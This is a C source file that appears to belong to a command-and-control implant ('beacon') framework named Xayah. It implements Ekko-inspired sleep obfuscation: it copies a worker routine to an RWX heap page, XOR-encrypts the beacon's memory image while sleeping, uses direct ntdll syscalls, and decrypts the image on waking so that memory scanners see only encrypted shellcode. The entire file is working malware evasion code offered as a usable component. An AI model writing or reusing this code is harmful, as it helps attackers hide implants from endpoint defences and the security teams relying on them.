/*
 * Sleep.c: XOR sleep obfuscation (Ekko-inspired, PIC-safe)
 *
 * Flow:
 *   1. Copy SleepWorker to a private RWX heap page
 *   2. SleepWorker encrypts the beacon image (XOR) via ntdll NtProtect
 *   3. SleepWorker waits via ntdll NtDelayExecution (not our encrypted stubs)
 *   4. SleepWorker decrypts the image and returns
 *
 * Memory scanners that dump during sleep see encrypted shellcode.
 * SleepWorker is fully self-contained (no calls into the beacon image).
 */

#include <Xayah.h>
#include <Evasion.h>
#include <Syscall.h>
#include <Memory.h>
#include <Debug.h>

typedef NTSTATUS (NTAPI *FN_NtProtectVM)(HANDLE, PVOID *, PSIZE_T, ULONG, PULONG);
typedef NTSTATUS (NTAPI *FN_NtDelay)(BOOLEAN, PLARGE_INTEGER);

typedef struct _SLEEP_CTX {
    PVOID          ImageBase;
    SIZE_T         ImageSize;
    BYTE           Key[ 16 ];
    FN_NtProtectVM NtProtect;
    FN_NtDelay     NtDelay;
    LONGLONG       Delay100ns;   /* negative relative */
} SLEEP_CTX, *PSLEEP_CTX;

/* ------------------------------------------------------------------ */
/* Locate shellcode image via PIC symbols: NEVER scan unmapped memory */
/* ------------------------------------------------------------------ */
extern VOID Start( VOID );   /* Assembly.asm .text$A entry */

static XAYAH VOID LocateImage( PVOID *Base, SIZE_T *Size )
{
    PBYTE Rip = (PBYTE)GetRIP();
    PBYTE Beg = (PBYTE)SYMBOL( Start );
    PBYTE End = NULL;

    /* Forward-only scan for ENDOFCODE (stays inside the mapped image) */
    for ( INT off = 0; off < 0x20000; off++ ) {
        PBYTE c = Rip + off;
        if ( c[0]=='E' && c[1]=='N' && c[2]=='D' && c[3]=='O' &&
             c[4]=='F' && c[5]=='C' && c[6]=='O' && c[7]=='D' && c[8]=='E' ) {
            End = c + 9;
            break;
        }
    }

    if ( !Beg || !End || End <= Beg ) {
        /* Sleep obfuscation disabled: safe fallback size unused */
        *Base = Beg ? Beg : Rip;
        *Size = 0;
        return;
    }
    *Base = Beg;
    *Size = (SIZE_T)( End - Beg );
}

/*
 * Runs from heap RWX: must NOT call back into the beacon image
 * (image is XOR-encrypted while this runs). XOR is inlined on purpose.
 */
XAYAH VOID SleepWorker( PSLEEP_CTX Ctx )
{
    PVOID  base = Ctx->ImageBase;
    SIZE_T sz   = Ctx->ImageSize;
    ULONG  old  = 0;
    PVOID  pb   = base;
    SIZE_T psz  = sz;
    SIZE_T i;

    Ctx->NtProtect( NtCurrentProcess(), &pb, &psz, PAGE_READWRITE, &old );

    for ( i = 0; i < Ctx->ImageSize; i++ )
        ( (PBYTE)Ctx->ImageBase )[ i ] ^= Ctx->Key[ i & 15 ];

    {
        LARGE_INTEGER d;
        d.QuadPart = Ctx->Delay100ns;
        Ctx->NtDelay( FALSE, &d );
    }

    for ( i = 0; i < Ctx->ImageSize; i++ )
        ( (PBYTE)Ctx->ImageBase )[ i ] ^= Ctx->Key[ i & 15 ];

    pb  = Ctx->ImageBase;
    psz = Ctx->ImageSize;
    Ctx->NtProtect( NtCurrentProcess(), &pb, &psz,
                    PAGE_EXECUTE_READWRITE, &old );
}

/* Marker after SleepWorker: MemCopy uses (EndSleepWorker - SleepWorker) */
XAYAH VOID EndSleepWorker( VOID ) { }

XAYAH VOID XayahSleep( DWORD Milliseconds )
{
    NAMESPACE_XAYAH

    if ( Milliseconds == 0 ) return;

    /* Fallback if image unknown */
    if ( !Instance->Session.BaseMemory || !Instance->Session.BaseSize ) {
        LARGE_INTEGER d;
        d.QuadPart = -( (LONGLONG)Milliseconds * 10000 );
        SysNtDelayExecution( FALSE, &d );
        return;
    }

    SLEEP_CTX Ctx;
    MemSet( &Ctx, 0, sizeof(Ctx) );
    Ctx.ImageBase   = Instance->Session.BaseMemory;
    Ctx.ImageSize   = Instance->Session.BaseSize;
    Ctx.NtProtect   = (FN_NtProtectVM)Instance->Win32.NtProtectDirect;
    Ctx.NtDelay     = (FN_NtDelay)Instance->Win32.NtDelayDirect;
    Ctx.Delay100ns  = -( (LONGLONG)Milliseconds * 10000 );

    if ( !Ctx.NtProtect || !Ctx.NtDelay ) {
        LARGE_INTEGER d;
        d.QuadPart = Ctx.Delay100ns;
        SysNtDelayExecution( FALSE, &d );
        return;
    }

    {
        unsigned int lo, hi;
        __asm__ volatile ( "rdtsc" : "=a"(lo), "=d"(hi) );
        for ( INT i = 0; i < 16; i++ ) {
            lo = lo * 1103515245 + 12345;
            Ctx.Key[ i ] = (BYTE)( lo >> 16 );
        }
    }

    {
        PBYTE wStart = (PBYTE)SYMBOL( SleepWorker );
        PBYTE wEnd   = (PBYTE)SYMBOL( EndSleepWorker );
        SIZE_T workerSize = (SIZE_T)( wEnd - wStart );
        if ( workerSize == 0 || workerSize > 0x1000 )
            workerSize = 0x300;

        PVOID page = NULL;
        SIZE_T region = workerSize;
        if ( !NT_SUCCESS( SysNtAllocateVirtualMemory(
                NtCurrentProcess(), &page, 0, &region,
                MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE ) ) || !page ) {
            LARGE_INTEGER d;
            d.QuadPart = Ctx.Delay100ns;
            SysNtDelayExecution( FALSE, &d );
            return;
        }

        MemCopy( page, wStart, workerSize );
        ( (VOID(*)(PSLEEP_CTX))page )( &Ctx );

        region = 0;
        SysNtFreeVirtualMemory( NtCurrentProcess(), &page, &region, MEM_RELEASE );
    }
}

/* Called once from EvasionInit */
XAYAH VOID SleepInitImage( VOID )
{
    NAMESPACE_XAYAH
    PVOID  hostMod = NULL;
    PVOID  imgBeg  = NULL;
    SIZE_T imgSz   = 0;

    LocateImage( &imgBeg, &imgSz );

    /*
     * XOR sleep encrypts [Start..ENDOFCODE]. Safe when that range is a real
     * mapping. Under testloader / VirtualAlloc the range can disagree with
     * host modules and we fault inside SleepWorker while the loader EXE keeps
     * running (looks like a "dead" agent). Use plain NtDelay in that case.
     */
    if ( imgSz && Instance->Win32.GetModuleHandleA )
        hostMod = Instance->Win32.GetModuleHandleA( NULL );

    if ( imgBeg && imgSz && hostMod && (PVOID)imgBeg != hostMod ) {
        Instance->Session.BaseMemory = imgBeg;
        Instance->Session.BaseSize   = 0;
        XDBG( "SleepInitImage: reflective load -> XOR sleep off" );
        return;
    }

    Instance->Session.BaseMemory = imgBeg;
    Instance->Session.BaseSize   = imgSz;
    if ( Instance->Session.BaseSize )
        XDBG( "SleepInitImage: base located (XOR sleep on)" );
    else
        XDBG( "SleepInitImage: locate failed: sleep XOR disabled" );
}
